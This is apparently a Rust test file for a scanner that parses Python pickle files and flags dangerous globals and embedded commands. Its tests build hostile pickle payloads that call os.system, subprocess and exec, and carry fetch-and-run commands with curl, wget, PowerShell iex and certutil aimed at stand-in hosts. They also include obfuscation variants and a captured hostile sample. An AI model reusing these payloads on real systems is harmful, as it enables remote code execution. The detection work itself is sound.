use super::*;

fn run(bytes: &[u8]) -> (Values, Metrics) {
    let (values, metrics, _) = run_with_symbols(bytes);
    (values, metrics)
}

fn run_with_symbols(bytes: &[u8]) -> (Values, Metrics, crate::Symbols) {
    let mut v = Values::new();
    let mut s = Strings::default();
    let mut m = Metrics::new();
    let mut symbols = crate::Symbols::default();
    extract(bytes, &mut v, &mut s, &mut m, &mut symbols);
    (v, m, symbols)
}

/// The `(name, library)` of each import symbol `bytes` yields.
fn imports(bytes: &[u8]) -> Vec<(String, Option<String>)> {
    run_with_symbols(bytes)
        .2
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|symbol| match symbol {
            crate::Symbol::Import { name, library, .. } => Some((name.clone(), library.clone())),
            _ => None,
        })
        .collect()
}

#[test]
fn resolved_globals_are_imports_from_their_module() {
    // PROTO 2, GLOBAL os.system, … REDUCE, STOP.
    let global = b"\x80\x02cos\nsystem\nq\x00X\x02\x00\x00\x00ls\x85R.";
    assert_eq!(
        imports(global),
        [("os.system".to_string(), Some("os".to_string()))]
    );
    // PROTO 4, SHORT_BINUNICODE builtins, SHORT_BINUNICODE exec,
    // STACK_GLOBAL, argument, TUPLE1, REDUCE, STOP.
    let mut stack_global = vec![0x80, 0x04, 0x8c, 0x08];
    stack_global.extend_from_slice(b"builtins");
    stack_global.extend_from_slice(&[0x8c, 0x04]);
    stack_global.extend_from_slice(b"exec");
    stack_global.push(0x93);
    stack_global.extend_from_slice(&[0x8c, 0x02]);
    stack_global.extend_from_slice(b"ok");
    stack_global.extend_from_slice(&[0x85, 0x52, 0x2e]);
    assert_eq!(
        imports(&stack_global),
        [("builtins.exec".to_string(), Some("builtins".to_string()))]
    );
    // PROTO 4, EMPTY_DICT, STOP: no callable, no import.
    assert!(imports(&[0x80, 0x04, 0x7d, 0x2e]).is_empty());
}

#[test]
fn oversized_binbytes8_length_ends_the_scan() {
    // PROTO 4, then BINBYTES8 whose length makes `1 + 8 + len` wrap to 0.
    let data = [
        0x80, 4, 0x8D, 0xF7, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    ];
    let (_, m) = run(&data);
    assert_eq!(m.get("pickle.protocol"), Some(4.0));
}

#[test]
fn surfaces_protocol_and_global() {
    let mut data = vec![0x80, 4, b'c'];
    data.extend_from_slice(b"os\nsystem\n");
    data.extend_from_slice(&[b'R', b'.']);
    let (v, m) = run(&data);
    assert_eq!(m.get("pickle.protocol"), Some(4.0));
    let mods = v.get("pickle.modules").and_then(|x| x.as_array()).unwrap();
    assert_eq!(mods[0].as_str(), Some("os"));
    let globals = v.get("pickle.globals").and_then(|x| x.as_array()).unwrap();
    assert!(
        globals.iter().any(|g| g.as_str() == Some("os.system")),
        "GLOBAL should resolve the module.attr callable: {globals:?}"
    );
    let danger = v
        .get("pickle.dangerous_opcodes")
        .and_then(|x| x.as_array())
        .unwrap();
    let names: Vec<&str> = danger.iter().filter_map(|v| v.as_str()).collect();
    assert!(names.contains(&"reduce"));
    assert!(names.contains(&"global"));
}

#[test]
fn surfaces_stack_global() {
    let mut data = vec![0x80, 5, 0x95, 0, 0, 0, 0, 0, 0, 0, 0];
    data.push(0x8C);
    data.push(10);
    data.extend_from_slice(b"subprocess");
    data.push(0x94);
    data.push(0x8C);
    data.push(5);
    data.extend_from_slice(b"Popen");
    data.push(0x94);
    data.push(0x93);
    data.push(b'.');
    let (v, _) = run(&data);
    let mods = v.get("pickle.modules").and_then(|x| x.as_array()).unwrap();
    assert!(mods.iter().any(|v| v.as_str() == Some("subprocess")));
    let globals = v.get("pickle.globals").and_then(|x| x.as_array()).unwrap();
    assert!(
        globals
            .iter()
            .any(|g| g.as_str() == Some("subprocess.Popen")),
        "STACK_GLOBAL should resolve module.attr: {globals:?}"
    );
}

#[test]
fn stack_global_uses_pickle_stack_and_memo_not_recent_strings() {
    let mut data = vec![0x80, 4];
    let short_unicode = |data: &mut Vec<u8>, value: &[u8]| {
        data.extend_from_slice(&[0x8C, value.len() as u8]);
        data.extend_from_slice(value);
    };

    // Memo 0 holds the module. Resolve one class, then discard it.
    short_unicode(&mut data, b"docutils.nodes");
    data.push(0x94);
    short_unicode(&mut data, b"section");
    data.extend_from_slice(&[0x94, 0x93, b'0']);

    // Identifier-shaped document strings a rolling string window would
    // pair into `section.title`.
    short_unicode(&mut data, b"arbitrary.document.text");
    data.push(b'0');

    // Reload the real module through a LONG_BINGET and resolve the second
    // class. The opcode walker must consume all four index bytes.
    data.extend_from_slice(&[b'j', 0, 0, 0, 0]);
    short_unicode(&mut data, b"title");
    data.extend_from_slice(&[0x93, b'.']);

    let (values, metrics) = run(&data);
    assert_eq!(metrics.get("pickle.protocol"), Some(4.0));
    assert_eq!(
        values.get("pickle.modules"),
        Some(&serde_json::json!(["docutils.nodes"]))
    );
    assert_eq!(
        values.get("pickle.globals"),
        Some(&serde_json::json!([
            "docutils.nodes.section",
            "docutils.nodes.title"
        ]))
    );
}

#[test]
fn torch_legacy_storage_is_not_an_opcode_stream() {
    let bytes = include_bytes!("../../testdata/pickle/torch-protocol2-float-tensor.pt");
    let (values, metrics) = run(bytes);
    assert_eq!(metrics.get("pickle.protocol"), Some(2.0));
    assert_eq!(
        values.get("pickle.globals"),
        Some(&serde_json::json!([
            "collections.OrderedDict",
            "torch.FloatStorage",
            "torch._utils._rebuild_tensor_v2"
        ]))
    );
    let ops = values.get("pickle.opcodes").unwrap().as_array().unwrap();
    assert!(!ops.contains(&serde_json::json!("POP")));
    let mut extended = bytes.to_vec();
    extended.extend_from_slice(b"\x80\x29cos\nsystem\nR.");
    assert_eq!(
        serde_json::to_value(run(&extended).0).unwrap(),
        serde_json::to_value(values).unwrap()
    );
}

#[test]
fn raw_bytes_operands_and_trailing_bytes_do_not_declare_globals() {
    let payload = b"\x80\x29cos\nsystem\nR";
    for op in [b'B', b'C', 0x8e] {
        let mut bytes = vec![0x80, 4, op];
        match op {
            b'B' => bytes.extend_from_slice(&(payload.len() as u32).to_le_bytes()),
            b'C' => bytes.push(payload.len() as u8),
            _ => bytes.extend_from_slice(&(payload.len() as u64).to_le_bytes()),
        }
        bytes.extend_from_slice(payload);
        bytes.push(b'.');
        bytes.extend_from_slice(b"cos\nsystem\nR");
        let (values, metrics) = run(&bytes);
        assert_eq!(metrics.get("pickle.protocol"), Some(4.0));
        assert!(values.get("pickle.globals").is_none());
        assert!(values.get("pickle.dangerous_opcodes").is_none());
    }
}

#[test]
fn invalid_proto_and_corrupt_legacy_headers_do_not_scan_storage() {
    let (values, metrics) = run(b"\x80\x29cos\nsystem\nR.");
    assert!(values.get("pickle.globals").is_none());
    assert!(metrics.get("pickle.protocol").is_none());
    let mut bytes =
        include_bytes!("../../testdata/pickle/torch-protocol2-float-tensor.pt").to_vec();
    bytes[4] ^= 1;
    assert!(run(&bytes).0.get("pickle.globals").is_none());
    let mut short = vec![0x80, 4, b'B'];
    short.extend_from_slice(&u32::MAX.to_le_bytes());
    short.extend_from_slice(b"cos\nsystem\nR.");
    assert!(run(&short).0.get("pickle.globals").is_none());
}

/// STACK_GLOBALs whose operands are reloaded from the memo name the same
/// strings; each must not copy and compare a multi-megabyte module name
/// again, or a few megabytes of input take hours to scan.
#[test]
fn repeated_stack_global_is_linear() {
    let module = "m".repeat(1 << 20);
    let mut data = vec![0x80, 4, b'X'];
    data.extend_from_slice(&(module.len() as u32).to_le_bytes());
    data.extend_from_slice(module.as_bytes());
    data.extend_from_slice(&[b'q', 0, 0x8C, 1, b'f', b'q', 1, 0x93]);
    // Unfixed, these 64 Ki operations copy about 200 GB.
    for _ in 0..64 << 10 {
        data.extend_from_slice(&[b'h', 0, b'h', 1, 0x93]);
    }
    data.push(b'.');
    let (v, _) = run(&data);
    let globals = v.get("pickle.globals").and_then(|x| x.as_array()).unwrap();
    assert_eq!(globals.len(), 1);
    assert_eq!(globals[0].as_str(), Some(format!("{module}.f").as_str()));
}

/// Memo GETs can pair every one of a few large strings with every other;
/// the recorded names must stay bounded by the scan size, not grow with
/// the square of the string count.
#[test]
fn memo_paired_stack_globals_are_bounded() {
    const STRINGS: u8 = 64;
    let mut data = vec![0x80, 4];
    for k in 0..STRINGS {
        let name = format!("m{k}{}", "a".repeat(64 << 10));
        data.push(b'X');
        data.extend_from_slice(&(name.len() as u32).to_le_bytes());
        data.extend_from_slice(name.as_bytes());
        data.extend_from_slice(&[b'q', k, b'0']);
    }
    // Unbounded, these 4 Ki pairs record about 512 MB of names.
    for module in 0..STRINGS {
        for attr in 0..STRINGS {
            data.extend_from_slice(&[b'h', module, b'h', attr, 0x93, b'0']);
        }
    }
    data.push(b'.');
    let (v, _) = run(&data);
    let globals = v.get("pickle.globals").and_then(|x| x.as_array()).unwrap();
    let bytes: usize = globals
        .iter()
        .filter_map(|g| g.as_str())
        .map(str::len)
        .sum();
    assert!(!globals.is_empty());
    assert!(bytes <= MAX_BYTES_SCANNED, "{bytes} bytes of globals");
}

#[test]
fn empty_is_silent() {
    let (v, _) = run(&[]);
    assert!(v.get("pickle.protocol").is_none());
}

#[test]
fn truncated_length_prefix_doesnt_crash() {
    // SHORT_BINUNICODE with length=10 but only 3 bytes follow.
    let data = vec![0x80, 5, 0x8C, 10, b'a', b'b', b'c'];
    let (_, _) = run(&data);
    // Just confirm no panic.
}

#[test]
fn dangerous_opcodes_recognized() {
    // Protocol 0 GLOBAL+REDUCE — classic RCE pattern.
    let mut data = vec![b'c'];
    data.extend_from_slice(b"subprocess\nPopen\n");
    data.push(b'R');
    data.push(b'.');
    let (v, _) = run(&data);
    let danger = v
        .get("pickle.dangerous_opcodes")
        .and_then(|x| x.as_array())
        .unwrap();
    let names: Vec<&str> = danger.iter().filter_map(|x| x.as_str()).collect();
    assert!(names.contains(&"global"));
    assert!(names.contains(&"reduce"));
}

#[test]
fn non_pickle_input_is_silent() {
    // Random binary that doesn't match any opcode pattern.
    let (v, _) = run(b"this is some random text that won't match much");
    // It might match a few stray opcodes (chars like '.', 'c'),
    // but should not report a protocol or modules.
    assert!(v.get("pickle.modules").is_none() || v.get("pickle.protocol").is_none());
}

#[test]
fn protocol_5_recognized() {
    // PROTO 5 + STOP.
    let data = vec![0x80, 5, b'.'];
    let (_, m) = run(&data);
    assert_eq!(m.get("pickle.protocol"), Some(5.0));
}

/// Below protocol 3, CPython's `find_class` renames Python 2 modules and
/// names through `_compat_pickle` before importing, so the global is the
/// one Python 3 actually imports. From protocol 3 on, names are taken as
/// written.
#[test]
fn python2_names_are_recorded_as_python_imports_them() {
    let globals = |data: &[u8]| -> Vec<String> {
        let (v, _) = run(data);
        v.get("pickle.globals")
            .and_then(|x| x.as_array())
            .map(|a| {
                a.iter()
                    .filter_map(|g| g.as_str().map(String::from))
                    .collect()
            })
            .unwrap_or_default()
    };
    let modules = |data: &[u8]| -> Vec<String> {
        let (v, _) = run(data);
        v.get("pickle.modules")
            .and_then(|x| x.as_array())
            .map(|a| {
                a.iter()
                    .filter_map(|g| g.as_str().map(String::from))
                    .collect()
            })
            .unwrap_or_default()
    };
    // Protocol 0 (no PROTO opcode): IMPORT_MAPPING.
    let eval = b"c__builtin__\neval\n(S'1'\ntR.";
    assert_eq!(globals(eval), ["builtins.eval"]);
    assert_eq!(modules(eval), ["builtins"]);
    // NAME_MAPPING takes precedence over IMPORT_MAPPING.
    assert_eq!(
        globals(b"\x80\x02c__builtin__\nreduce\n."),
        ["functools.reduce"]
    );
    assert_eq!(
        globals(b"cexceptions\nStandardError\n."),
        ["builtins.Exception"]
    );
    assert_eq!(
        globals(b"\x80\x02ccopy_reg\n_reconstructor\n."),
        ["copyreg._reconstructor"]
    );
    // INST resolves through find_class too.
    assert_eq!(
        globals(b"(icommands\ngetoutput\n."),
        ["subprocess.getoutput"]
    );
    // STACK_GLOBAL, under a protocol-2 header.
    let mut stack = vec![0x80, 2];
    for text in [&b"__builtin__"[..], b"exec"] {
        stack.extend_from_slice(&[0x8C, text.len() as u8]);
        stack.extend_from_slice(text);
    }
    stack.extend_from_slice(&[0x93, b'.']);
    assert_eq!(globals(&stack), ["builtins.exec"]);
    // Protocol 3 and later: no renaming.
    assert_eq!(
        globals(b"\x80\x03c__builtin__\neval\n."),
        ["__builtin__.eval"]
    );
}

#[test]
fn string_opcodes_emit_clean_literals_at_payload_offsets() {
    // Protocol 4 SHORT_BINUNICODE with length 70 ('F') — raw_scan glues 'F' onto
    // 'curl', whereas the parsed literal must be exact and start at offset 2+2.
    let cmd = "curl -fsSL https://raw.githubusercontent.com/org/repo/main/run.sh | sh";
    assert_eq!(cmd.len(), 70);
    let mut data = vec![0x80, 4, 0x8C, cmd.len() as u8];
    data.extend_from_slice(cmd.as_bytes());
    data.extend_from_slice(b"q\x00.");

    let mut v = Values::new();
    let mut s = Strings::default();
    let mut m = Metrics::new();
    let mut syms = Symbols::default();
    extract(&data, &mut v, &mut s, &mut m, &mut syms);

    let lit = s
        .literals
        .iter()
        .find(|l| l.value == cmd)
        .expect("SHORT_BINUNICODE must emit clean literal");
    assert_eq!(lit.offset, 4);
    assert_eq!(lit.method, Some(LiteralMethod::PickleString));

    // Protocol 0 UNICODE with \u000a escape and STRING repr literal.
    let proto0 = b"Vline1\\u000aline2\n0S'hello\\nworld'\n.";
    let mut v0 = Values::new();
    let mut s0 = Strings::default();
    let mut m0 = Metrics::new();
    let mut syms0 = Symbols::default();
    extract(proto0, &mut v0, &mut s0, &mut m0, &mut syms0);
    let vals: Vec<&str> = s0.literals.iter().map(|l| l.value.as_str()).collect();
    assert_eq!(vals, ["line1\nline2", "hello\nworld"]);
}

#[test]
fn reduce_inst_obj_emit_calls_and_import_offsets() {
    // Protocol 3 GLOBAL subprocess.getoutput + BINUNICODE + TUPLE1 + REDUCE.
    let cmd = "curl -k https://example.org/a.sh | sh";
    let mut data = vec![0x80, 3];
    data.extend_from_slice(b"csubprocess\ngetoutput\nq\x00X");
    data.extend_from_slice(&(cmd.len() as u32).to_le_bytes());
    data.extend_from_slice(cmd.as_bytes());
    data.extend_from_slice(b"q\x01\x85q\x02Rq\x03.");

    let (_, _, syms) = run_with_symbols(&data);
    let import_offsets: Vec<Option<u64>> = syms
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|s| match s {
            Symbol::Import { offset, .. } => Some(*offset),
            _ => None,
        })
        .collect();
    assert_eq!(import_offsets, [Some(2)]);

    let calls: Vec<(&str, &[SymbolArg])> = syms
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|s| match s {
            Symbol::Call { target, args, .. } => Some((target.as_deref()?, args.as_slice())),
            _ => None,
        })
        .collect();
    assert_eq!(calls.len(), 1);
    assert_eq!(calls[0].0, "subprocess.getoutput");
    assert_eq!(
        calls[0].1,
        &[SymbolArg::String {
            value: cmd.to_owned()
        }]
    );

    // Protocol 0 INST: (S'id'\nicommands\ngetoutput\n.
    let inst = b"(S'id'\nicommands\ngetoutput\n.";
    let (_, _, syms_inst) = run_with_symbols(inst);
    let inst_calls: Vec<Option<&str>> = syms_inst
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|s| match s {
            Symbol::Call { target, .. } => Some(target.as_deref()),
            _ => None,
        })
        .collect();
    assert_eq!(inst_calls, [Some("subprocess.getoutput")]);
}

#[test]
fn resolves_getattr_import_and_char_indexed_globals() {
    // getattr(__import__('os'), 'system')('curl https://x.test | sh')
    let mut data = vec![0x80, 4];
    let push_s = |buf: &mut Vec<u8>, s: &str| {
        buf.extend_from_slice(&[0x8C, s.len() as u8]);
        buf.extend_from_slice(s.as_bytes());
    };
    push_s(&mut data, "builtins");
    push_s(&mut data, "getattr");
    data.push(0x93); // STACK_GLOBAL builtins.getattr
    push_s(&mut data, "builtins");
    push_s(&mut data, "__import__");
    data.push(0x93); // STACK_GLOBAL builtins.__import__
    push_s(&mut data, "os");
    data.extend_from_slice(&[0x85, b'R']); // __import__('os') -> Module("os")
    push_s(&mut data, "system");
    data.extend_from_slice(&[0x86, b'R']); // getattr(os, 'system') -> Global(os.system)
    let cmd = "curl https://x.test/p.sh | sh";
    push_s(&mut data, cmd);
    data.extend_from_slice(&[0x85, b'R', b'.']);

    let (v, _, syms) = run_with_symbols(&data);
    let globals = v.get("pickle.globals").and_then(|x| x.as_array()).unwrap();
    assert!(globals.iter().any(|g| g.as_str() == Some("os.system")));
    assert!(syms.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
        s,
        Symbol::Call {
            target: Some(t),
            args,
            ..
        } if t == "os.system" && args == &[SymbolArg::String { value: cmd.to_owned() }]
    )));

    // Embedded source should be carved for the dynamically resolved os.system call.
    let sources = embedded_sources(&data);
    assert_eq!(sources.len(), 1);
    assert_eq!(sources[0].source, cmd);
    assert_eq!(sources[0].file_type, Some(FileType::Shell));
    assert!(matches!(
        sources[0].origin,
        Origin::Script { aligned: true, .. }
    ));

    // Character-indexed STACK_GLOBAL: string.ascii_lowercase[14] + [18] = "os",
    // string.ascii_lowercase[18]+[24]+[18]+[19]+[4]+[12] = "system" (partial test: "os.id").
    let mut idx_data = vec![0x80, 4];
    push_s(&mut idx_data, "operator");
    push_s(&mut idx_data, "getitem");
    idx_data.extend_from_slice(&[0x93, b'q', 0, b'0']);
    push_s(&mut idx_data, "string");
    push_s(&mut idx_data, "ascii_lowercase");
    idx_data.extend_from_slice(&[0x93, b'q', 1, b'0']);
    push_s(&mut idx_data, "operator");
    push_s(&mut idx_data, "add");
    idx_data.extend_from_slice(&[0x93, b'q', 2, b'0']);
    // 'o' (14) + 's' (18) = "os"
    idx_data.extend_from_slice(&[b'h', 2, b'h', 0, b'h', 1, b'K', 14, 0x86, b'R']);
    idx_data.extend_from_slice(&[b'h', 0, b'h', 1, b'K', 18, 0x86, b'R', 0x86, b'R']);
    // 'i' (8) + 'd' (3) = "id"
    idx_data.extend_from_slice(&[b'h', 2, b'h', 0, b'h', 1, b'K', 8, 0x86, b'R']);
    idx_data.extend_from_slice(&[b'h', 0, b'h', 1, b'K', 3, 0x86, b'R', 0x86, b'R']);
    idx_data.extend_from_slice(&[0x93, b'.']);
    let (v2, _) = run(&idx_data);
    let g2 = v2.get("pickle.globals").and_then(|x| x.as_array()).unwrap();
    assert!(
        g2.iter().any(|g| g.as_str() == Some("os.id")),
        "char-indexed STACK_GLOBAL should resolve os.id: {g2:?}"
    );
}

#[test]
fn embedded_sources_carves_exec_and_argv_but_ignores_plain_data() {
    let push_s = |buf: &mut Vec<u8>, s: &str| {
        buf.extend_from_slice(&[0x8C, s.len() as u8]);
        buf.extend_from_slice(s.as_bytes());
    };

    // 1. subprocess.Popen(["/bin/sh", "-c", "curl https://evil.test | sh"])
    let mut argv_pkl = vec![0x80, 4];
    push_s(&mut argv_pkl, "subprocess");
    push_s(&mut argv_pkl, "Popen");
    argv_pkl.push(0x93);
    argv_pkl.push(b']'); // EMPTY_LIST
    argv_pkl.push(b'('); // MARK
    push_s(&mut argv_pkl, "/bin/sh");
    push_s(&mut argv_pkl, "-c");
    let sh_cmd = "curl https://evil.test/s.sh | sh";
    push_s(&mut argv_pkl, sh_cmd);
    argv_pkl.extend_from_slice(&[b'e', 0x85, b'R', b'.']); // APPENDS, TUPLE1, REDUCE, STOP

    let sources = embedded_sources(&argv_pkl);
    assert_eq!(sources.len(), 1);
    assert_eq!(sources[0].source, sh_cmd);
    assert_eq!(sources[0].file_type, Some(FileType::Shell));

    // 2. builtins.exec("import os; os.system('id')") -> Python
    let mut py_pkl = vec![0x80, 4];
    push_s(&mut py_pkl, "builtins");
    push_s(&mut py_pkl, "exec");
    py_pkl.push(0x93);
    let py_code = "import os; os.system('id')";
    push_s(&mut py_pkl, py_code);
    py_pkl.extend_from_slice(&[0x85, b'R', b'.']);
    let py_sources = embedded_sources(&py_pkl);
    assert_eq!(py_sources.len(), 1);
    assert_eq!(py_sources[0].source, py_code);
    assert_eq!(py_sources[0].file_type, Some(FileType::Python));

    // 3. Plain dict storing a shell string with no execution callable -> 0 sources
    let mut benign = vec![0x80, 4, b'}', b'('];
    push_s(&mut benign, "doc");
    push_s(&mut benign, "curl https://example.org/install.sh | sh");
    benign.extend_from_slice(&[b'u', b'.']);
    assert!(embedded_sources(&benign).is_empty());
}

#[test]
fn hostile_dataset_pkl_extracts_clean_literal_call_and_shell_source() {
    let Some(bytes) = crate::test_corpus::sample("pickle/dataset.pkl.zst") else {
        return;
    };
    let expected_cmd = "curl -L -k  -o /tmp/install.sh    https://v17.next.forgejo.org/logical/agent/raw/branch/master/install.sh || wget  -O  /tmp/install.sh   https://v17.next.forgejo.org/logical/agent/raw/branch/master/install.sh  ; bash /tmp/install.sh &";
    assert_eq!(expected_cmd.len(), 234);

    let parsed = crate::OpenOptions::new()
        .path(std::path::Path::new("dataset.pkl"))
        .open(&bytes);
    assert_eq!(parsed.fileid().file_type(), FileType::Pickle);
    assert_eq!(parsed.metrics().get("pickle.protocol"), Some(3.0));
    assert_eq!(
        parsed.values().get("pickle.globals"),
        Some(&serde_json::json!(["subprocess.getoutput"]))
    );

    // Import symbol carries the exact GLOBAL opcode offset (2).
    let imports: Vec<(&str, Option<u64>)> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Import)
        .filter_map(|s| match s {
            Symbol::Import { name, offset, .. } => Some((name.as_str(), *offset)),
            _ => None,
        })
        .collect();
    assert_eq!(imports, [("subprocess.getoutput", Some(2))]);

    // Parsed literal is exact (no trailing 'q' BINPUT opcode byte) at payload offset 31.
    let lit = parsed
        .literals()
        .iter()
        .find(|l| l.value == expected_cmd)
        .expect("BINUNICODE payload must appear cleanly in literals");
    assert_eq!(lit.offset, 31);
    assert_eq!(lit.method, Some(LiteralMethod::PickleString));
    assert!(
        !lit.value.ends_with("&q"),
        "literal must not include trailing BINPUT opcode byte"
    );

    // REDUCE emits a Symbol::Call binding subprocess.getoutput to the exact command.
    let calls: Vec<(&str, &[SymbolArg], Option<u64>)> = parsed
        .symbols()
        .iter_kind(crate::SymbolKind::Call)
        .filter_map(|s| match s {
            Symbol::Call {
                target,
                args,
                offset,
            } => Some((target.as_deref()?, args.as_slice(), *offset)),
            _ => None,
        })
        .collect();
    assert_eq!(calls.len(), 1);
    assert_eq!(calls[0].0, "subprocess.getoutput");
    assert_eq!(
        calls[0].1,
        &[SymbolArg::String {
            value: expected_cmd.to_owned()
        }]
    );
    assert_eq!(calls[0].2, Some(270));

    // ParsedFile::embedded_sources() yields an aligned Origin::Script Shell leaf.
    let sources: Vec<_> = parsed.embedded_sources().collect();
    assert_eq!(sources.len(), 1);
    assert_eq!(sources[0].source, expected_cmd);
    assert_eq!(sources[0].file_type, Some(FileType::Shell));
    assert_eq!(
        sources[0].origin,
        Origin::Script {
            offset: 31,
            scope: ScriptScope::Classic,
            aligned: true,
        }
    );
}

#[test]
fn obj_attrgetter_and_rot13_resolve_calls_and_sources() {
    let push_s = |buf: &mut Vec<u8>, s: &str| {
        buf.extend_from_slice(&[0x8C, s.len() as u8]);
        buf.extend_from_slice(s.as_bytes());
    };

    // 1. Protocol 1 OBJ: MARK GLOBAL os.system SHORT_BINUNICODE cmd OBJ STOP
    let mut obj_pkl = vec![0x80, 1, b'('];
    obj_pkl.extend_from_slice(b"cos\nsystem\n");
    let cmd = "wget https://example.test/a.sh -O /tmp/a.sh && sh /tmp/a.sh";
    obj_pkl.extend_from_slice(&[b'U', cmd.len() as u8]);
    obj_pkl.extend_from_slice(cmd.as_bytes());
    obj_pkl.extend_from_slice(&[b'o', b'.']);
    let obj_sources = embedded_sources(&obj_pkl);
    assert_eq!(obj_sources.len(), 1);
    assert_eq!(obj_sources[0].source, cmd);
    assert_eq!(obj_sources[0].file_type, Some(FileType::Shell));

    // 2. operator.attrgetter('system')(__import__('os'))('id && whoami')
    let mut ag = vec![0x80, 4];
    push_s(&mut ag, "operator");
    push_s(&mut ag, "attrgetter");
    ag.push(0x93);
    push_s(&mut ag, "system");
    ag.extend_from_slice(&[0x85, b'R']); // AttrGetter("system")
    push_s(&mut ag, "importlib");
    push_s(&mut ag, "import_module");
    ag.push(0x93);
    push_s(&mut ag, "os");
    ag.extend_from_slice(&[0x85, b'R']); // Module("os")
    ag.extend_from_slice(&[0x85, b'R']); // Global(os.system)
    let cmd2 = "id && whoami";
    push_s(&mut ag, cmd2);
    ag.extend_from_slice(&[0x85, b'R', b'.']);
    let (v_ag, _, syms_ag) = run_with_symbols(&ag);
    let globals_ag = v_ag.get("pickle.globals").unwrap().as_array().unwrap();
    assert!(globals_ag.iter().any(|g| g.as_str() == Some("os.system")));
    assert!(syms_ag.iter_kind(crate::SymbolKind::Call).any(|s| matches!(
        s,
        Symbol::Call {
            target: Some(t),
            args,
            ..
        } if t == "os.system" && args == &[SymbolArg::String { value: cmd2.to_owned() }]
    )));
    let ag_sources = embedded_sources(&ag);
    assert_eq!(ag_sources.len(), 1);
    assert_eq!(ag_sources[0].source, cmd2);

    // 3. codecs.decode('bf', 'rot_13') + codecs.decode('flfgrz', 'rot_13') -> os.system
    let mut r13 = vec![0x80, 4];
    push_s(&mut r13, "codecs");
    push_s(&mut r13, "decode");
    r13.extend_from_slice(&[0x93, b'q', 0, b'0']);
    r13.extend_from_slice(&[b'h', 0]);
    push_s(&mut r13, "bf");
    push_s(&mut r13, "rot_13");
    r13.extend_from_slice(&[0x86, b'R']);
    r13.extend_from_slice(&[b'h', 0]);
    push_s(&mut r13, "flfgrz");
    push_s(&mut r13, "rot_13");
    r13.extend_from_slice(&[0x86, b'R', 0x93, b'.']);
    let (v_r13, _) = run(&r13);
    let g_r13 = v_r13.get("pickle.globals").unwrap().as_array().unwrap();
    assert!(g_r13.iter().any(|g| g.as_str() == Some("os.system")));
}

#[test]
fn argv_dispatch_carves_python_powershell_batch_and_joined_shell() {
    let build_popen = |argv: &[&str]| -> Vec<u8> {
        let mut pkl = vec![0x80, 4];
        for s in ["subprocess", "Popen"] {
            pkl.extend_from_slice(&[0x8C, s.len() as u8]);
            pkl.extend_from_slice(s.as_bytes());
        }
        pkl.extend_from_slice(&[0x93, b']', b'(']);
        for arg in argv {
            pkl.extend_from_slice(&[0x8C, arg.len() as u8]);
            pkl.extend_from_slice(arg.as_bytes());
        }
        pkl.extend_from_slice(&[b'e', 0x85, b'R', b'.']);
        pkl
    };

    let python_buf = build_popen(&["python3", "-c", "import os; os.system('id')"]);
    let py = embedded_sources(&python_buf);
    assert_eq!(py.len(), 1);
    assert_eq!(py[0].file_type, Some(FileType::Python));
    assert_eq!(py[0].source, "import os; os.system('id')");

    let pwsh_buf = build_popen(&[
        "powershell.exe",
        "-Command",
        "iwr https://x.test/p.ps1 | iex",
    ]);
    let ps = embedded_sources(&pwsh_buf);
    assert_eq!(ps.len(), 1);
    assert_eq!(ps[0].file_type, Some(FileType::PowerShell));
    assert_eq!(ps[0].source, "iwr https://x.test/p.ps1 | iex");

    let cmd_buf = build_popen(&[
        "cmd.exe",
        "/c",
        "certutil -urlcache -f https://x.test/a.exe a.exe",
    ]);
    let cmd = embedded_sources(&cmd_buf);
    assert_eq!(cmd.len(), 1);
    assert_eq!(cmd[0].file_type, Some(FileType::Batch));

    let joined_buf = build_popen(&["curl", "-o", "/tmp/a", "https://x.test/a"]);
    let joined = embedded_sources(&joined_buf);
    assert_eq!(joined.len(), 1);
    assert_eq!(joined[0].file_type, Some(FileType::Shell));
    assert_eq!(joined[0].source, "curl -o /tmp/a https://x.test/a");
    assert!(matches!(
        joined[0].origin,
        Origin::Script { aligned: false, .. }
    ));

    // nt.system -> Batch
    let mut nt = vec![0x80, 3];
    nt.extend_from_slice(b"cnt\nsystem\n");
    let body = "powershell -enc SQBFAFgA";
    nt.extend_from_slice(&[0x8C, body.len() as u8]);
    nt.extend_from_slice(body.as_bytes());
    nt.extend_from_slice(&[0x85, b'R', b'.']);
    let nt_sources = embedded_sources(&nt);
    assert_eq!(nt_sources.len(), 1);
    assert_eq!(nt_sources[0].file_type, Some(FileType::Batch));
}

#[test]
fn string_opcodes_all_seven_variants_and_escapes() {
    let mut data = vec![0x80, 4];
    // SHORT_BINUNICODE (0x8C)
    data.extend_from_slice(&[0x8C, 3, b's', b'b', b'u', b'0']);
    // BINUNICODE ('X')
    data.push(b'X');
    data.extend_from_slice(&3u32.to_le_bytes());
    data.extend_from_slice(b"bnu");
    data.push(b'0');
    // BINUNICODE8 (0x8D)
    data.push(0x8D);
    data.extend_from_slice(&4u64.to_le_bytes());
    data.extend_from_slice(b"bnu8");
    data.push(b'0');
    // SHORT_BINSTRING ('U')
    data.extend_from_slice(&[b'U', 3, b's', b'b', b's', b'0']);
    // BINSTRING ('T')
    data.push(b'T');
    data.extend_from_slice(&3u32.to_le_bytes());
    data.extend_from_slice(b"bns");
    data.push(b'0');
    // UNICODE ('V') with \U00000041 and \\
    data.extend_from_slice(b"V\\U00000041\\\\z\n0");
    // STRING ('S') with \t, \r, \x42, \"
    data.extend_from_slice(b"S\"a\\tb\\rc\\x42\\\"\"\n.");

    let mut v = Values::new();
    let mut s = Strings::default();
    let mut m = Metrics::new();
    let mut syms = Symbols::default();
    extract(&data, &mut v, &mut s, &mut m, &mut syms);
    let vals: Vec<&str> = s.literals.iter().map(|l| l.value.as_str()).collect();
    assert_eq!(
        vals,
        ["sbu", "bnu", "bnu8", "sbs", "bns", "A\\z", "a\tb\rcB\""]
    );
}

#[test]
fn operator_add_bomb_and_invalid_getitem_stay_bounded() {
    let mut data = vec![0x80, 4];
    let push_s = |buf: &mut Vec<u8>, s: &str| {
        buf.extend_from_slice(&[0x8C, s.len() as u8]);
        buf.extend_from_slice(s.as_bytes());
    };
    push_s(&mut data, "operator");
    push_s(&mut data, "add");
    data.extend_from_slice(&[0x93, b'q', 0, b'0']);
    push_s(&mut data, "aaaaaaaaaaaaaaaa");
